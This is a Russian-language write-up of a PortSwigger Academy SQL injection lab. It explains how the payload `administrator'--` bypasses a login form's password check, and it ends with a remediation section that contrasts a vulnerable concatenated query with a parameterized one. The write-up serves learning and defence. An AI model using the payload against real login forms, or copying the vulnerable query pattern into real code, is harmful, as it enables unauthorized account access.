# SQL Injection: Обход аутентификации (Login Bypass)

**Сложность:** Apprentice
**Источник:** PortSwigger Web Security Academy
**Уязвимость:** SQL Injection (Auth Bypass)

## 🎯 Цель
Обойти форму авторизации и войти в систему под пользователем `administrator`, не зная пароля.

## 🔍 Разведка
Форма входа отправляет данные методом POST. Запрос в базе данных выглядит примерно так:
`SELECT * FROM users WHERE username = 'USER_INPUT' AND password = 'PASS_INPUT'`

При вводе одинарной кавычки `'` сервер возвращает ошибку `500 Internal Server Error`. Это подтверждает наличие SQL-инъекции.

## ⚔️ Эксплуатация
Чтобы обойти проверку пароля, мы комментируем оставшуюся часть запроса с помощью `--`.

**Payload:**
- **Username:** `administrator'--`
- **Password:** `123`

**Как это работает на уровне БД:**
`SELECT * FROM users WHERE username = 'administrator'--' AND password = '...'`

Сервер находит пользователя `administrator`, игнорирует всё после `--`, и приложение авторизует нас.

![Решение лаборатории №2](./02-login-bypass-solved.png)

## 🛡️ Как это исправить (Remediation)
Использовать параметризованные запросы (Prepared Statements).

*Пример на Python (sqlite3):*
```python
# УЯЗВИМО (конкатенация строк):
query = f"SELECT * FROM products WHERE category = '{user_input}'"

# БЕЗОПАСНО (параметризованный запрос):
query = "SELECT * FROM products WHERE category = ?"
cursor.execute(query, (user_input,))
